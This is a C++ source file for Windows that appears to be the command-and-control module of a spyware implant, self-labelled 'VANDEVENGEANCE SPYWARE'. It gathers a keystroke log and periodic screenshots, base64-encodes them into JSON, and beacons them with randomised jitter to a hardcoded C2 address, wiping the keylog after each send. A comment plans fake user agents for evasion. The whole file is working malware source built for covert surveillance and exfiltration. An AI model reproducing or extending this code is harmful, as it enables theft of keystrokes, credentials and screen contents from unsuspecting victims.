#include <comms.h>

using json = nlohmann::json;

std::string createJsonPayload(std::string logPath, std::string ssPath) {
    std::ifstream inpFile(logPath);
    if (!inpFile.is_open()) {
        std::cerr << "Failed to open file" << std::endl;
        return "";
    }

    try {
        std::string keylog(
            (std::istreambuf_iterator<char>(inpFile)),
            std::istreambuf_iterator<char>()
        );

        std::string ss = Base64Encode(getRawBytes(ssPath));

        json j;
        j["kblog"] = keylog;
        j["screenshot"] = ss;

        return j.dump(4);
    } catch (const json::parse_error& e) {
        std::cerr << "JSON parse error: " << e.what() << std::endl;
    }
    return "";
}

std::vector<BYTE> getRawBytes(const std::string& filePath) {
    std::cout << "Attempting to open file: " << filePath << std::endl;
    std::ifstream file(filePath, std::ios::binary | std::ios::ate); // ate = at end (of file)
    if (!file.is_open()) {
        std::cerr << "Failed to open file " << filePath << std::endl;
        return {};
    }

    std::streamsize fileSize = file.tellg();    // returns current byte offset from beginning of file (file size)
    file.seekg(0, std::ios::beg);               // resets offset to beginning for subsequent file.read() to work 

    std::vector<BYTE> buffer(fileSize); 
    if (!file.read(reinterpret_cast<char*>(buffer.data()), fileSize)) {
        std::cerr << "Failed to read file" << filePath << std::endl;
        return {};
    }

    return buffer;
}

std::string Base64Encode(const std::vector<BYTE>& rawBytes) {
    if (rawBytes.empty()) return "";

    DWORD base64Len = 0;
    const DWORD flags = CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF;

    if (!CryptBinaryToStringA(
        rawBytes.data(),
        static_cast<DWORD>(rawBytes.size()),
        flags,
        nullptr,
        &base64Len)) {
        return "";
    }

    std::string encoded(base64Len, '\0');

    if (!CryptBinaryToStringA(
        rawBytes.data(),
        static_cast<DWORD>(rawBytes.size()),
        flags,
        &encoded[0],
        &base64Len)) {
        return "";
    }

    encoded.resize(base64Len);
    return encoded;
}

std::wstring genRandomFilename(size_t length, const std::wstring& ext) {
    const std::wstring chars = L"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";

    std::random_device rd;
    std::mt19937 generator(rd());
    std::uniform_int_distribution<> dist(0, chars.size() - 1);

    std::wstring filename;
    filename.reserve(length + ext.size());
    for (size_t i = 0; i < length; ++i) {
        filename += chars[dist(generator)];
    }    

    return filename + ext;
}

bool SendJsonPost(const std::wstring& host, INTERNET_PORT port, const std::wstring& endpoint, const std::string& jsonPayload, bool useHttps) {
    // Add multiple fake user agents to randomly choose from: Mozilla/5.0 ...
    HINTERNET hSession = WinHttpOpen(
        L"VANDEVENGEANCE SPYWARE/1.0",
        WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), port, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return false;
    }

    // better to create Session for entire time or for each request?

    DWORD flags = useHttps ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(
        hConnect,
        L"POST",
        endpoint.c_str(),
        NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES,
        flags
    );
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return false;
    }

    LPCWSTR headers = L"Content-Type: application/json\r\n";

    BOOL bResults = WinHttpSendRequest(
        hRequest,
        headers,
        -1L,
        (LPVOID)jsonPayload.data(),
        static_cast<DWORD>(jsonPayload.size()),
        static_cast<DWORD>(jsonPayload.size()),
        0
    );

    if (bResults) {
        bResults = WinHttpReceiveResponse(hRequest, NULL);
    } else {
        std::cout << "Failed to deliver HTTP Request to C2 Server. Check connection or smth." << std::endl;
    }

    if (bResults) {
        DWORD statusCode = 0;
        DWORD statusCodeSize = sizeof(statusCode);
        WinHttpQueryHeaders(
            hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX,
            &statusCode,
            &statusCodeSize,
            WINHTTP_NO_HEADER_INDEX
        );
        std::cout << "HTTP Status: " << statusCode << std::endl;
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return bResults == TRUE;
}

void beaconLoop(std::string logPath) {
    std::srand(static_cast<unsigned int>(std::time(nullptr)));

    std::wstring tempPath(MAX_PATH + 1, L'\0');
    DWORD len = GetTempPath2W(static_cast<DWORD>(tempPath.size()), tempPath.data());
    if (len == 0 || len >= tempPath.size()) {
        std::cerr << "GetTempPath2W failed" << std::endl;
        return;
    }
    tempPath.resize(len);

    while (true) {
        std::cout << "beaconLoop() reached" << std::endl;
        int jitter = 100 + rand() % 50; // 10 - 15 seconds jitter
        std::cout << "Beaconing time jitter: " << jitter / 10.0 << " seconds" << std::endl;
        for (int i = 0; i < jitter; i++) {
            std::this_thread::sleep_for(std::chrono::milliseconds(100));
        }

        std::wstring randomFilename = genRandomFilename(12, L".png");
        std::wcout << "Random filename: " << randomFilename << std::endl;
        std::wstring screenshotPath = tempPath + randomFilename;
        
        SaveScreenToPNG(screenshotPath.data());
        std::wcout << "Successfully saved screenshot to: " << screenshotPath << std::endl;

        std::string payloadToSend = createJsonPayload(logPath, wstr2str(screenshotPath));
        /*
        std::string debugPayload = R"(
            {
                "name": "Micky VandeVen",
                "email": "mickyvdv@spursofficial.com",
                "active": true
            }
        )";
        */
        bool rv = SendJsonPost(L"172.16.44.141", 5000, L"/result", payloadToSend, false);
        if (!rv) {
            std::cerr << "Failed to exfiltrate json data to c2 server endpoint /result" << std::endl;
        } else {
            std::filesystem::resize_file(logPath, 0);
        }
    }
}